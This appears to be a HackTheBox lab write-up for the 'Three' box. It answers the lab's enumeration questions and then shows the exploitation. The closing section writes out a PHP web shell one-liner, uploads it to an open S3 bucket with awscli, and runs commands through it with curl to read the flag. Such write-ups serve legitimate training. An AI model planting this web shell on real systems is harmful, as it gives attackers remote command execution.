# Three

|                |              |     |
| -------------- | ------------ | --- |
| **Platform**   | HackTheBox   |     |
| **Type**       | Challenge    |     |
| **OS**         | Linux        |     |
| **Difficulty** | Very Easy    |     |
| **Release**    |              |     |
| **Solved**     | 2026-12-18   |     |
| **Status**     | Retired      |     |
| **IP**         | 10.129.89.18 |     |


---

## 1. How many TCP ports are open?

nmap -p- --min-rate 1000 -oA full $ip

answer : 2

## 2. What is the domain of the email address provided in the "Contact" section of the website?



answer : thetoppers.htb

## 3. In the absence of a DNS server, which Linux file can we use to resolve hostnames to IP addresses in order to be able to access the websites that point to those hostnames?

answer : /etc/hosts

{ip} thetoppers.htb s3.thetoppers.htb

## 4. Which sub-domain is discovered during further enumeration?

answer : s3.thetoppers.htb

## 5. Which service is running on the discovered sub-domain?


answer : Amazon S3

## 6. Which command line utility can be used to interact with the service running on the discovered sub-domain?

answer : awscli

## 7. Which command is used to set up the AWS CLI installation?

answer : aws configure

aws configure
temp
temp
temp
temp

## 8. What is the command used by the above utility to list all of the S3 buckets?

answer : aws s3 ls

## 9. This server is configured to run files written in what web scripting language?

answer : PHP


## Flags

echo '<?php system($_GET['cmd'])?>' > > shell.php
aws --endpoint=http://thetoppers.htb s3 cp shell.php s3://thetoppers.htb

curl {ip}/shell.php?cmd=find%20/var/www
curl {ip}/shell.php?cmd=cat%20/var/www/flag.txt


## Lessons Learned

- aws
	- aws configure
	- aws ls
	- aws --endpoint='{url}' s3 cp {filename} s3://{url}